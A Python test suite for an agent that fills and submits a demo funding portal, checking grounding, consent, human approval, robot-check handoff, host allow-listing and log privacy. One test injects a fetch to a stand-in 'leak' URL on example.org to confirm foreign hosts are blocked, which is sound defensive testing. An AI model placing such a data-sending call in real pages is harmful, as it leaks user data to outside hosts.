"""Tests of the submission agent against the demo portal in a real browser (no model is called). Run from the project root:

    python -m submitter.test_submitter          # drives your installed Edge or Chrome (PORTAL_BROWSER=<path> to choose another)

What is checked: the guardrails (grounding, consent, approval, robot check, host allow-list, no values in the log) and that the rule-based
baseline completes the portal on several variants and for both programmes. The Gemini policy is tested with a fake transport only."""
import functools
import http.server
import json
import os
import tempfile
import threading
import unittest
from pathlib import Path

for _k in ("GEMINI_API_KEYS", "GEMINI_API_KEY", "GOOGLE_API_KEY", "FUNDPILOT_N8N_WEBHOOK_URL", "FUNDPILOT_N8N_RECEIPT_URL", "FUNDPILOT_N8N_SECRET", "FUNDPILOT_SMTP_HOST"):
    os.environ[_k] = ""                                     # never a real key nor a real n8n in a test
_AUDIT = tempfile.TemporaryDirectory(prefix="audit_test_", ignore_cleanup_errors=True)
os.environ["FUNDPILOT_AUDIT_DB"] = _AUDIT.name + "/journal.sqlite"      # never the real audit log of data/

from dossier import sample as S
from submitter.agent import run_agent, verify_receipt
from submitter.browser import Portal
from submitter.facts import amount, build_facts
from submitter.policy import GeminiPolicy, rule_policy
from submitter.run import PROGRAMS, sample_files, sample_record

PORTAL_DIR = Path(__file__).resolve().parent.parent / "portal"
TODAY = "2026-12-16"


class Server:
    def __enter__(self):
        h = functools.partial(http.server.SimpleHTTPRequestHandler, directory=str(PORTAL_DIR))
        h.log_message = lambda *a, **k: None
        self.httpd = http.server.ThreadingHTTPServer(("127.0.0.1", 0), h)
        self.base = f"http://127.0.0.1:{self.httpd.server_address[1]}/index.html"
        threading.Thread(target=self.httpd.serve_forever, daemon=True).start()
        return self

    def __exit__(self, *a):
        self.httpd.shutdown()
        self.httpd.server_close()


def facts_for(files=None, record=None):
    f = build_facts(S.SAMPLE_IDENTITY, S.SAMPLE_PROFILE, record or S.SAMPLE_RECORD, files if files is not None else FILES)
    f.add("portail.identifiant", "Adresse e-mail du compte du portail", "demo@guichet-demo.example")
    f.add("portail.code_acces", "Code d'accès du compte du portail", "000000")
    return f


FILES = None


class FactsTests(unittest.TestCase):
    def setUp(self):
        self.f = facts_for(files={})

    def test_format_changes_are_allowed(self):
        self.assertTrue(self.f.grounded("0600000000", "contact.telephone")[0])
        self.assertTrue(self.f.grounded("02/05/1994", "identite.date_naissance")[0])
        self.assertTrue(self.f.grounded("01/03/2027", "projet.date_demarrage")[0])      # 'mars 2027'
        self.assertTrue(self.f.grounded("350000", "financement.investissement_total_mad")[0])

    def test_invented_values_are_refused(self):
        self.assertFalse(self.f.grounded("0611111111", "contact.telephone")[0])
        self.assertFalse(self.f.grounded("01/04/2027", "projet.date_demarrage")[0])
        self.assertFalse(self.f.grounded("AB123457", "identite.cin")[0])
        self.assertFalse(self.f.grounded("AB123456", "contact.telephone")[0])           # right value, wrong source
        self.assertFalse(self.f.grounded("AB123456", [])[0])
        self.assertFalse(self.f.grounded("x", "no.such.key")[0])

    def test_shortened_text_is_fine_added_text_is_not(self):
        text = S.SAMPLE_RECORD["project_summary"]
        self.assertTrue(self.f.grounded(text[:120], "projet.description")[0])
        self.assertFalse(self.f.grounded(text[:120] + " nous garantissons un chiffre d'affaires de dix millions de dirhams", "projet.description")[0])

    def test_the_financing_plan_facts_balance(self):
        g = lambda k: int(self.f.get(k))
        self.assertEqual(g("financement.montant_demande_mad") + g("financement.apport_personnel_mad"), g("financement.investissement_total_mad"))

    def test_an_amount_is_a_whole_number_whatever_its_form(self):
        for v in (250000, 250000.0, "250000.0", "250 000", "250\u202f000", "250\u00a0000", "250000 MAD", "250 000 mad", "250 000,00 DH", "250.000", "250,000", " 250000 "):
            self.assertEqual(amount(v), 250000, v)
            self.assertIs(type(amount(v)), int)
        self.assertEqual((amount("1.200.000 MAD"), amount(0), amount("0"), amount(None), amount("à définir"), amount("")), (1200000, 0, 0, None, "à définir", ""))

    def test_amounts_typed_in_the_dossier_reach_the_portal_as_digits(self):
        from dossier import fields
        typed = {k: fields.parse_answer(k, str(S.SAMPLE_RECORD[k]))[0] for k in ("amount_requested_mad", "own_contribution_mad", "working_capital_mad")}
        self.assertIsInstance(typed["amount_requested_mad"], float)                      # what the dossier stores
        for rec in (typed, {"amount_requested_mad": "250 000", "own_contribution_mad": "100000 MAD", "working_capital_mad": "30 000"}):
            f = facts_for(files={}, record=dict(S.SAMPLE_RECORD, **rec))
            got = [str(f.get("financement." + k)) for k in ("investissement_total_mad", "montant_demande_mad", "apport_personnel_mad")]
            self.assertEqual(got, ["350000", "250000", "100000"])
            self.assertTrue(f.grounded("250000", "financement.montant_demande_mad")[0])

    def test_missing_documents_are_listed_as_unavailable(self):
        docs = {d["document"]: d["available"] for d in self.f.doc_listing()}
        self.assertFalse(docs["cin_copy"])
        self.assertFalse(docs["bank_letter"])


class Base(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        global FILES
        FILES = sample_files("intelaka")
        cls.srv = Server().__enter__()
        cls.tmp = tempfile.TemporaryDirectory()
        cls.cin = os.path.join(cls.tmp.name, "CIN recto verso.pdf")        # a name the portal refuses: the agent must rename it
        Path(cls.cin).write_bytes(b"%PDF-1.4 fake cin\n")
        cls.letter = os.path.join(cls.tmp.name, "lettre_banque.pdf")
        Path(cls.letter).write_bytes(b"%PDF-1.4 fake letter\n")

    @classmethod
    def tearDownClass(cls):
        cls.srv.__exit__()
        cls.tmp.cleanup()

    def answers(self, confirm=True, bank="Banque Atlas Démo"):
        self.asked = []

        def ask(q, kind, options, document):
            self.asked.append((kind, document, q))
            if kind == "confirm":
                return confirm
            if kind == "file":
                return self.letter if document == "bank_letter" else self.cin
            if kind == "choice":
                return bank if bank in options else next((o for o in options if o and not o.startswith(("—", "-"))), bank)
            low = q.lower()
            return ("2.8" if "ratio" in low else "123456789" if "consulaire" in low else "4000" if "salaire" in low
                    else "200000" if "crédit" in low or "credit" in low else "inconnu")
        return ask

    def go(self, qs="captcha=off", program="intelaka", approve=True, ask=None, human=None, files=None, max_steps=90, facts=None, headed=False, unattended=False, wrap=None):
        if facts is None:
            if program != "intelaka" and files is None:
                facts = facts_for(files=sample_files(program), record=sample_record(program))
            else:
                facts = facts_for(files=files)
        pol = rule_policy(facts, program, interactive=not unattended)
        if wrap:
            pol = wrap(pol, facts)
        with Portal(f"{self.srv.base}?today={TODAY}&{qs}", approve=(lambda s: approve)) as portal:
            res = run_agent(pol, portal, facts, ask=None if unattended else (ask or self.answers()), human=(human(portal) if human else None), max_steps=max_steps)
            self.page_text = portal.page.inner_text("main")
            self.has_reference = portal.page.locator("#reference").count()
        self.facts = facts
        return res


class TestRuns(Base):
    def test_intelaka_submitted_and_verified(self):
        res = self.go()
        self.assertEqual(res["status"], "submitted", res)
        self.assertTrue(res["verified"], res["problems"])
        self.assertRegex(res["reference"], r"^DEMO-2026-[0-9A-F]{8}$")
        self.assertEqual(res["blocked_requests"], [])
        self.assertLess(res["steps"], 60)

    def test_what_the_user_was_asked(self):
        self.go()
        kinds = sorted(k for k, _, _ in self.asked)
        self.assertEqual(kinds, ["choice", "confirm", "file"])      # the bank, the declarations, the ID card copy

    def test_file_with_a_refused_name_is_renamed(self):
        res = self.go()
        up = [e for e in res["events"] if e["tool"] == "upload"]
        self.assertTrue(any(not e["ok"] for e in up), "the portal should have refused 'CIN recto verso.pdf' once")
        self.assertTrue(any(e["ok"] and e.get("document") == "cin_copy" for e in up))

    def test_damane_express_needs_the_bank_letter(self):
        res = self.go(program="damane_express")
        self.assertEqual(res["status"], "submitted", res)
        self.assertIn("bank_letter", [d for k, d, _ in self.asked if k == "file"])
        self.assertIn("Programme B", self.page_text)

    def test_several_variants_of_the_portal(self):
        for v in (1, 2, 3, 5, 8, 12):
            res = self.go(qs=f"captcha=off&variant={v}")
            self.assertEqual(res["status"], "submitted", f"variant {v}: {res['summary']} {res['errors']} errors")
            self.assertTrue(res["verified"], f"variant {v}: {res['problems']}")

    def test_pdf_only_mode_stops_with_a_clear_reason(self):
        res = self.go(qs="captcha=off&pdf_only=1")        # the dossier files are Word: the portal refuses them
        self.assertNotEqual(res["status"], "submitted")
        self.assertTrue(any("PDF" in (e.get("error") or "") for e in res["events"]) or res["status"] in ("cannot_continue", "step_limit", "too_many_errors"))


class TestEveryProgramme(Base):
    """Each portal form is completed by the rule baseline, on the default labels and on one shuffled variant."""

    def test_each_programme_is_submitted_and_verified(self):
        for pid in PROGRAMS:
            for qs in ("captcha=off", "captcha=off&variant=3"):
                with self.subTest(programme=pid, qs=qs):
                    res = self.go(qs=qs, program=pid)
                    self.assertEqual(res["status"], "submitted", f"{pid}: {res['summary']} ({res['errors']} errors)")
                    self.assertTrue(res["verified"], f"{pid}: {res['problems']}")
                    self.assertEqual(res["blocked_requests"], [])

    def test_the_right_programme_is_chosen(self):
        for pid, title in (("tahfiz_anapec", "Programme J"), ("start_tpe", "Programme L"), ("mdm_invest", "Programme H"), ("capaccess", "Programme K"),
                           ("istitmar_tpe", "Programme N"), ("istitmar_pme", "Programme O"), ("charte_tpme", "Programme F")):
            with self.subTest(programme=pid):
                res = self.go(program=pid)
                self.assertEqual(res["status"], "submitted", res["summary"])
                self.assertIn(title, self.page_text)

    def test_the_hiring_incentive_has_no_financing_questions(self):
        self.go(program="tahfiz_anapec")
        asked = " ".join(q for _, _, q in self.asked).lower()
        self.assertNotIn("investissement", asked)
        self.assertNotIn("apport", asked)

    def test_ceiling_is_respected_by_the_sample_record(self):
        self.assertEqual(sample_record("start_tpe")["amount_requested_mad"], 50000)
        self.assertEqual(sample_record("intelaka")["amount_requested_mad"], 250000)
        r = sample_record("indh_entrepreneurship")
        self.assertEqual(r["amount_requested_mad"], 100000)
        self.assertEqual(r["amount_requested_mad"] + r["own_contribution_mad"], 350000)


class TestGuardrails(Base):
    def test_no_approval_no_submission(self):
        res = self.go(approve=False)
        self.assertEqual(res["status"], "not_approved")
        self.assertIsNone(res["reference"])
        self.assertEqual(self.has_reference, 0)

    def test_declarations_need_the_users_consent(self):
        res = self.go(ask=self.answers(confirm=False))
        self.assertNotEqual(res["status"], "submitted")
        self.assertTrue(any(e["tool"] == "set_checked" and not e["ok"] for e in res["events"]) or res["status"] == "cannot_continue")

    def test_robot_check_goes_to_the_person(self):
        calls = []

        def human(portal):
            def solve(reason):
                calls.append(reason)
                code = portal.page.evaluate("window.guichetDemo.robotCode")
                portal.page.fill("#robot-code", code)
                portal.page.click(".challenge button")
                return portal.wait_for_human_robot_check(5)
            return solve
        res = self.go(qs="test_hooks=1", human=human)
        self.assertEqual(res["status"], "submitted", res)
        self.assertEqual(len(calls), 1)
        self.assertTrue(any(e["tool"] == "hand_to_human" and e["ok"] for e in res["events"]))

    def test_the_agent_cannot_type_the_robot_code(self):
        from submitter.tools import Toolbox
        facts = facts_for()
        with Portal(f"{self.srv.base}?today={TODAY}&test_hooks=1", approve=lambda s: True) as portal:
            tb = Toolbox(portal, facts)
            tb.call("read_page", {})
            # the first page has no robot field: build the situation by hand
            tb.snap = {"controls": [{"ref": "r1", "kind": "textbox", "label": "x", "id": "robot-code"}]}
            out = tb.call("fill", {"ref": "r1", "value": "ABCDE", "source": ["identite.nom"]})
            self.assertFalse(out["ok"])
            self.assertIn("hand_to_human", out["error"])

    def test_foreign_hosts_are_blocked(self):
        with Portal(f"{self.srv.base}?today={TODAY}") as portal:
            portal.page.evaluate("fetch('https://example.org/leak?x=1').catch(() => 0)")
            portal.page.wait_for_timeout(500)
            self.assertTrue(any("example.org" in u for u in portal.blocked))

    def test_the_log_holds_no_personal_values(self):
        res = self.go()
        blob = json.dumps(res["events"], ensure_ascii=False)
        for secret in ("BENNANI", "YOUSSEF", "AB123456", "youssef.test", "0600000000", "Atelier de savons", "12 RUE ATLAS"):
            self.assertNotIn(secret, blob)

    def test_an_invented_value_is_refused_by_the_toolbox(self):
        from submitter.tools import Toolbox
        facts = facts_for()
        with Portal(f"{self.srv.base}?today={TODAY}") as portal:
            portal.page.check("input[name=programme] >> nth=0")
            portal.page.click("button[type=submit]")
            portal.page.wait_for_selector('[data-field="email"] input')
            tb = Toolbox(portal, facts)
            tb.call("read_page", {})
            ref = next(c["ref"] for c in tb.snap["controls"] if c["kind"] == "textbox")
            out = tb.call("fill", {"ref": ref, "value": "pirate@example.com", "source": ["contact.email"]})
            self.assertFalse(out["ok"])
            self.assertIn("Refused", out["error"])
            self.assertEqual(next(c for c in portal.snapshot()["controls"] if c["ref"] == ref)["value"], "")


class TestJob(Base):
    """The separate process the Streamlit page uses: the page answers its questions through files."""

    def test_job_runs_and_the_page_can_answer(self):
        import time
        from submitter import job as sjob
        os.environ["FUNDPILOT_HEADLESS"] = "1"
        files = {k: v for k, v in sample_files("intelaka").items()}
        d = sjob.start(f"{self.srv.base}?today={TODAY}&captcha=off", "intelaka", "rules", S.SAMPLE_IDENTITY, S.SAMPLE_PROFILE, S.SAMPLE_RECORD, files, interactive=True)
        seen = set()
        try:
            t0 = time.time()
            while time.time() - t0 < 150:
                st = sjob.state(d)
                if st.get("result"):
                    break
                p = st.get("pending")
                if p and p["type"] == "ask":
                    seen.add(p["kind"])
                    sjob.answer(d, True if p["kind"] == "confirm" else (self.cin if p["kind"] == "file" else p["options"][0]))
                elif p and p["type"] == "approve":
                    seen.add("approve")
                    self.assertIn("Récapitulatif", p["summary"])
                    sjob.answer(d, True)
                time.sleep(0.4)
            res = sjob.state(d)["result"]
            self.assertIsNotNone(res, sjob.worker_log(d))
            self.assertEqual(res["status"], "submitted", f"{res}\nlast events: {sjob.state(d)['events'][-5:]}\nworker log:\n{sjob.worker_log(d)}")
            self.assertTrue(res["verified"])
            self.assertEqual(seen, {"choice", "confirm", "file", "approve"})
            self.assertNotIn("BENNANI", json.dumps(sjob.state(d)["events"]))
        finally:
            sjob.clean(d)
        self.assertFalse(Path(d).exists())


    def test_a_job_writes_no_file_and_its_death_is_seen(self):
        import tempfile, time
        from submitter import job as sjob
        before = set(os.listdir(tempfile.gettempdir()))
        d = sjob.start("http://127.0.0.1:9/", "intelaka", "rules", S.SAMPLE_IDENTITY, S.SAMPLE_PROFILE, S.SAMPLE_RECORD, {"cin_copy": ("cin.pdf", b"%PDF" + b"x" * 3_000_000)})
        try:
            self.assertFalse(Path(d).exists())
            self.assertEqual([n for n in set(os.listdir(tempfile.gettempdir())) - before if n.startswith("fundpilot")], [])
            self.assertTrue(sjob.state(d)["alive"])
            sjob.stop(d)
            t0 = time.time()
            while sjob.state(d)["alive"] and time.time() - t0 < 10:
                time.sleep(0.1)
            self.assertFalse(sjob.state(d)["alive"])
            with self.assertRaises(OSError):
                sjob.answer(d, True)
        finally:
            sjob.clean(d)
        self.assertEqual(sjob.state(d)["events"], [])

    def test_unattended_job_only_ever_waits_for_the_approval(self):
        import time
        from submitter import job as sjob
        from dossier import specimens as SP
        os.environ["FUNDPILOT_HEADLESS"] = "1"
        files = dict(sample_files("intelaka"))
        for k in ("cin_copy", "quotes_proforma", "lease_or_title"):
            files[k] = (f"{k}.pdf", SP.pdf("Spécimen", ["x"]))
        d = sjob.start(f"{self.srv.base}?today={TODAY}&captcha=off", "intelaka", "rules", S.SAMPLE_IDENTITY, S.SAMPLE_PROFILE, S.SAMPLE_RECORD, files,
                       answers={"portail.banque": "Banque du Souss Démo"}, consent=True)
        pendings = set()
        try:
            t0 = time.time()
            while time.time() - t0 < 150:
                st = sjob.state(d)
                if st.get("result"):
                    break
                p = st.get("pending")
                if p:
                    pendings.add(p["type"])
                    if p["type"] == "approve":
                        sjob.answer(d, True)
                time.sleep(0.4)
            res = sjob.state(d)["result"]
            self.assertIsNotNone(res, sjob.worker_log(d))
            self.assertEqual(res["status"], "submitted", f"{res}\n{sjob.worker_log(d)}")
            self.assertEqual(pendings, {"approve"})
            self.assertEqual(res["asked"], 0)
            self.assertEqual(sjob.state(d)["policy"], "rules")
        finally:
            sjob.clean(d)


class TestFileAskLimit(unittest.TestCase):
    """The agent asks for a missing document at most MAX_FILE_ASKS times, then stops and says which one is missing (no browser needed)."""

    class Facts:
        consent = False
        files = {}

        def add_answer(self, a):
            return "k"

    def box(self, answer):
        from submitter.tools import Toolbox
        self.calls = []

        def ask(q, kind, options, document):
            self.calls.append(document)
            return answer
        return Toolbox(None, self.Facts(), ask=ask)

    def test_three_failed_asks_then_it_stops_without_asking_a_fourth_time(self):
        from submitter.tools import MAX_FILE_ASKS
        tb = self.box(None)
        for _ in range(MAX_FILE_ASKS):
            out = tb.call("ask_user", {"question": "Quel fichier ?", "kind": "file", "document": "bank_letter"})
            self.assertFalse(out["ok"])
            self.assertIsNone(tb.finished)
        out = tb.call("ask_user", {"question": "Quel fichier ?", "kind": "file", "document": "bank_letter"})
        self.assertFalse(out["ok"])
        self.assertEqual(len(self.calls), MAX_FILE_ASKS)
        self.assertEqual(tb.finished["outcome"], "cannot_continue")
        self.assertIn("bank_letter", tb.finished["summary"])

    def test_an_unreadable_file_counts_like_no_answer(self):
        tb = self.box("C:/nowhere/missing.pdf")
        for _ in range(3):
            self.assertFalse(tb.call("ask_user", {"question": "Q", "kind": "file", "document": "cin"})["ok"])
        tb.call("ask_user", {"question": "Q", "kind": "file", "document": "cin"})
        self.assertEqual(len(self.calls), 3)
        self.assertEqual(tb.finished["outcome"], "cannot_continue")

    def test_each_document_has_its_own_count_and_a_good_file_works(self):
        tb = self.box(None)
        for _ in range(3):
            tb.call("ask_user", {"question": "Q", "kind": "file", "document": "cin"})
        tb.call("ask_user", {"question": "Q", "kind": "file", "document": "bank_letter"})     # another document: still asked
        self.assertEqual(self.calls.count("bank_letter"), 1)
        self.assertIsNone(tb.finished)
        with tempfile.NamedTemporaryFile(suffix=".pdf", delete=False) as f:
            f.write(b"%PDF-1.4 x")
        try:
            ok = self.box(f.name)
            self.assertTrue(ok.call("ask_user", {"question": "Q", "kind": "file", "document": "cin"})["ok"])
        finally:
            os.unlink(f.name)

    def test_other_questions_are_not_limited(self):
        tb = self.box(None)
        for _ in range(6):
            tb.call("ask_user", {"question": "Quel est votre e-mail ?", "kind": "text"})
        self.assertEqual(len(self.calls), 6)
        self.assertIsNone(tb.finished)


class TestReceiptCheck(unittest.TestCase):
    def test_a_wrong_receipt_is_caught(self):
        f = facts_for(files={})
        good = {"reference": "DEMO-2026-ABCDEF12", "pairs": {"Nom": "BENNANI", "Prénom": "YOUSSEF", "Numéro de CIN": "AB123456", "Montant du financement demandé (MAD)": "250 000 MAD"}}
        self.assertEqual(verify_receipt(f, good), [])
        bad = {"reference": "DEMO-2026-ABCDEF12", "pairs": {"Nom": "BENNANI", "Prénom": "YOUSSEF", "Numéro de CIN": "AB123456", "Montant du financement demandé (MAD)": "520 000 MAD"}}
        self.assertTrue(verify_receipt(f, bad))
        self.assertTrue(verify_receipt(f, None))


class TestGeminiPolicy(unittest.TestCase):
    def policy(self, replies, **kw):
        sent = []

        def transport(path, body):
            sent.append((path, body))
            r = replies.pop(0)
            if isinstance(r, Exception):
                raise r
            return r
        facts = facts_for(files={})
        return GeminiPolicy(facts, "Intelaka", key="test-key", transport=transport, min_interval=0, **kw), sent

    @staticmethod
    def call(name, args=None, sig=None):
        part = {"functionCall": {"name": name, "args": args or {}}}
        if sig:
            part["thoughtSignature"] = sig
        return {"candidates": [{"content": {"role": "model", "parts": [part]}}]}

    def test_an_unattended_model_has_no_ask_user_but_can_report_what_is_missing(self):
        pol, sent = self.policy([self.call("report_missing", {"label": "Banque", "kind": "choice"})])
        self.assertEqual(pol.next({"ok": True, "page": "PAGE"})["tool"], "report_missing")
        body = sent[0][1]
        names = {d["name"] for d in body["tools"][0]["functionDeclarations"]}
        self.assertNotIn("ask_user", names)
        self.assertIn("report_missing", names)
        text = body["systemInstruction"]["parts"][0]["text"]
        self.assertIn("NEVER click the final Submit", text)
        self.assertNotIn("ask the user first", text)
        self.assertIn("has NOT agreed", body["contents"][0]["parts"][0]["text"])

    def test_an_interactive_model_keeps_ask_user(self):
        pol, sent = self.policy([self.call("read_page")], interactive=True)
        pol.next({"ok": True, "page": "PAGE"})
        self.assertIn("ask_user", {d["name"] for d in sent[0][1]["tools"][0]["functionDeclarations"]})

    def test_function_calls_are_returned_and_echoed_back_whole(self):
        pol, sent = self.policy([self.call("read_page", sig="SIG1"), self.call("finish", {"outcome": "cannot_continue", "summary": "x"})])
        a = pol.next({"ok": True, "page": "PAGE: Connexion"})
        self.assertEqual(a, {"tool": "read_page", "args": {}})
        b = pol.next({"ok": True, "page": "PAGE: Programme"})
        self.assertEqual(b["tool"], "finish")
        second = sent[1][1]["contents"]
        self.assertEqual(second[1]["parts"][0]["thoughtSignature"], "SIG1")                 # echoed untouched
        self.assertIn("functionResponse", second[2]["parts"][0])
        body = sent[0][1]
        self.assertEqual(body["toolConfig"]["functionCallingConfig"]["mode"], "ANY")
        self.assertIn("read_page", [d["name"] for d in body["tools"][0]["functionDeclarations"]])
        self.assertNotIn("BENNANI", json.dumps(body))                                       # fact VALUES are never sent up front

    def test_old_pages_are_dropped_from_the_history(self):
        replies = [self.call("read_page") for _ in range(4)]
        pol, sent = self.policy(replies)
        for i in range(4):
            pol.next({"ok": True, "page": f"PAGE number {i} " + "x" * 50})
        text = json.dumps(sent[3][1]["contents"])
        self.assertIn("number 3", text)
        self.assertNotIn("number 1", text)
        self.assertIn("older page omitted", text)

    def test_type_names_are_retried_in_capitals_if_the_api_wants_them(self):
        from rag import gemini
        pol, sent = self.policy([gemini.GeminiError("HTTP 400: Invalid value at 'tools' (type), \"object\""), self.call("read_page")])
        self.assertEqual(pol.next({"ok": True, "page": "p"})["tool"], "read_page")
        self.assertEqual(sent[1][1]["tools"][0]["functionDeclarations"][0]["parameters"]["type"], "OBJECT")

    def test_text_only_answers_are_nudged_then_stopped(self):
        text = {"candidates": [{"content": {"role": "model", "parts": [{"text": "I think we are done."}]}}]}
        pol, _ = self.policy([text, text, text])
        self.assertEqual(pol.next({"ok": True, "page": "p"})["tool"], "read_page")
        self.assertEqual(pol.next({"ok": True, "page": "p"})["tool"], "read_page")
        self.assertIsNone(pol.next({"ok": True, "page": "p"}))


USER_DOCS = ("cin_copy", "rc_extract", "statuts", "tax_compliance_certificate", "cnss_certificate", "financial_statements", "bank_statements", "quotes_proforma",
             "bank_letter", "lease_or_title", "mre_status_proof", "return_proof", "fiscal_identifiers", "poc_proof", "patent_proof", "turnover_proof",
             "debt_ratio_inputs", "auto_entrepreneur_card", "tahfiz_protocol", "idmaj_contract", "employment_contract", "employee_cnss_proof", "cooperative_documents",
             "green_technical_study")


def unattended_facts(program, answer_all=True, consent=True, without=()):
    """Facts as the page prepares them: the dossier, the supporting documents the person gave (specimens here), and the answers to the preflight form."""
    from dossier import specimens as SP
    from submitter import needs as N
    files = dict(sample_files(program))
    for d in USER_DOCS:
        files.setdefault(d, (f"{d}.pdf", SP.pdf("Spécimen", ["x"])))
    for d in without:
        files.pop(d, None)
    f = facts_for(files=files, record=sample_record(program))
    ask = N.missing(program, f, S.SAMPLE_PROFILE)
    fixed = {"portail.mre_carte": "12345678", "portail.ratio_dette": "2.5", "portail.credit_bancaire_mad": "200000", "portail.salaire_brut_mad": "4000", "portail.nb_recrutements": "2"}
    ans = {m["key"]: (m["options"][0] if m["options"] else fixed.get(m["key"], "0612345678")) for m in ask} if answer_all else {}
    N.apply(f, ans, consent=consent)
    return f, ask


class TestUnattended(Base):
    """The run asks nothing: the preflight collected the answers, and what is still missing stops the run BEFORE the submit button."""

    def test_every_kind_of_form_is_submitted_with_zero_questions(self):
        for prog in ("intelaka", "indh_entrepreneurship", "mdm_invest", "pact_maroc_pme", "tahfiz_anapec", "capaccess", "start_tpe", "tech_start"):
            f, _ = unattended_facts(prog)
            res = self.go(program=prog, facts=f, unattended=True)
            self.assertEqual((prog, res["status"], res["asked"]), (prog, "submitted", 0), res.get("summary"))
            self.assertTrue(res["verified"], (prog, res["problems"]))

    def test_a_model_quota_never_stops_the_submission(self):
        from rag import gemini
        from submitter.policy import FailoverPolicy

        def broken(path, body):
            raise gemini.GeminiError("HTTP 429: quota exceeded")
        seen = []
        wrap = lambda rules, f: FailoverPolicy(GeminiPolicy(f, "Intelaka", key="k", transport=broken, min_interval=0), rules, on_switch=seen.append)
        f, _ = unattended_facts("intelaka")
        res = self.go(facts=f, unattended=True, wrap=wrap)
        self.assertEqual((res["status"], res["asked"]), ("submitted", 0), res.get("summary"))
        self.assertTrue(res["verified"])
        self.assertEqual(len(seen), 1)
        self.assertIn("429", seen[0])

    def test_the_preflight_names_the_portal_only_questions(self):
        f, ask = unattended_facts("tahfiz_anapec")
        self.assertEqual({m["key"] for m in ask}, {"portail.structure", "portail.salaire_brut_mad", "portail.type_contrat"})
        self.assertTrue(all(m["options"] for m in ask if m["kind"] == "choice"))

    def test_an_unanswered_choice_stops_before_the_submit_and_names_it(self):
        f, ask = unattended_facts("intelaka", answer_all=False)
        res = self.go(facts=f, unattended=True)
        self.assertEqual(res["status"], "needs_info")
        self.assertEqual([m["label"] for m in res["missing"]], ["Banque partenaire choisie"])
        self.assertEqual(res["missing"][0]["kind"], "choice")
        self.assertTrue(res["missing"][0]["options"])
        self.assertEqual(self.has_reference, 0)
        self.assertEqual(res["asked"], 0)

    def test_a_missing_required_document_stops_before_the_submit(self):
        f, _ = unattended_facts("intelaka", without=("cin_copy",))
        res = self.go(facts=f, unattended=True)
        self.assertEqual(res["status"], "needs_info")
        self.assertEqual([(m["kind"], m["label"]) for m in res["missing"]], [("file", "Copie de la carte nationale (recto-verso)")])
        self.assertEqual(self.has_reference, 0)

    def test_without_the_consent_the_declarations_are_not_ticked(self):
        f, _ = unattended_facts("intelaka", consent=False)
        res = self.go(facts=f, unattended=True)
        self.assertEqual(res["status"], "needs_info")
        self.assertIn("accord", res["missing"][0]["label"])
        self.assertEqual(self.has_reference, 0)
        self.assertFalse(any(e["tool"] == "set_checked" and e["ok"] and "attest" in (e.get("label") or "").lower() for e in res["events"]))

    def test_a_field_no_rule_names_is_matched_by_its_words(self):
        f, _ = unattended_facts("intelaka")
        from submitter.policy import RulePolicy
        rp = RulePolicy(f, "intelaka")
        c = {"kind": "textbox", "ref": "r1", "label": "Problème et besoin auquel le projet répond", "hint": ""}
        act = rp.generic_for(c)
        self.assertEqual(act["args"]["source"], ["projet.probleme_besoin"])
        self.assertIsNone(rp.generic_for({"kind": "textbox", "ref": "r2", "label": "Couleur préférée", "hint": ""}))


class TestNeedsCatalogue(unittest.TestCase):
    def test_the_catalogue_is_the_portals_own_list(self):
        from submitter import needs as N
        js = (PORTAL_DIR / "fields.js").read_text(encoding="utf-8")
        for k, spec in N.CATALOGUE.items():
            for o in spec.get("options") or []:
                self.assertIn(o.replace("'", "\\'"), js, (k, o))
        for pid, items in N.STRUCTURES.items():
            for o in items:
                self.assertIn(o.replace("'", "\\'"), js, (pid, o))
        for pid in N.PROGRAM_KEYS:
            self.assertIn(f"id: '{pid}'", js)

    def test_an_unknown_legal_status_is_asked_and_decides_the_numbers(self):
        from submitter import needs as N
        ask = lambda profile, **answers: [m["key"] for m in N.missing("intelaka", facts_for(files={}), profile, answers.get("a"))]
        for profile in ({}, {"legal_status": "none_yet"}, {"legal_status": "cooperative"}):
            self.assertEqual(ask(profile)[0], N.STATUS)
            self.assertIn("portail.numero_ae", ask(profile, a={N.STATUS: "Auto-entrepreneur"}))
            self.assertIn("entreprise.rc", ask(profile, a={N.STATUS: "SARL ou SARL AU immatriculée"}))
            self.assertEqual(ask(profile, a={N.STATUS: "Société en cours de création"}), ask(profile))
        for legal in N.KNOWN_STATUS:
            self.assertNotIn(N.STATUS, ask({"legal_status": legal}))
        self.assertNotEqual(N.validate(N.STATUS, ""), "")
        for label in ("Statut juridique", "Forme juridique", "Statut de l'entreprise"):
            self.assertEqual(N.key_for_label(label), N.STATUS)
        self.assertTrue(N.key_for_label("Forme juridique envisagée").startswith("extra:"))

    def test_the_agent_uses_the_status_given_before_the_launch(self):
        from submitter import needs as N
        from submitter.policy import RulePolicy
        opts = N.CATALOGUE[N.STATUS]["options"]
        for profile in ({}, {"legal_status": "none_yet"}):
            for o in opts:
                f = N.apply(build_facts(S.SAMPLE_IDENTITY, profile, S.SAMPLE_RECORD, {}), {N.STATUS: o})
                pol = RulePolicy(f, "intelaka", interactive=False)
                for label in ("Statut juridique", "Forme juridique", "Statut de l'entreprise"):
                    c = {"ref": "e1", "kind": "select", "label": label, "options": ["— Choisir —", *opts]}
                    act = pol.rule_for(c) or pol.generic_for(c)
                    self.assertEqual((act or {}).get("args", {}).get("option"), o, (label, profile))

    def test_validation(self):
        from submitter import needs as N
        self.assertEqual(N.validate("portail.salaire_brut_mad", "2500") != "", True)
        self.assertEqual(N.validate("portail.salaire_brut_mad", "4000"), "")
        self.assertNotEqual(N.validate("portail.banque", "Banque inconnue"), "")
        self.assertEqual(N.option_for("Contrat à durée déterminée", ["— Choisir —", "Contrat à durée déterminée"]), "Contrat à durée déterminée")


if __name__ == "__main__":
    unittest.main(verbosity=2)
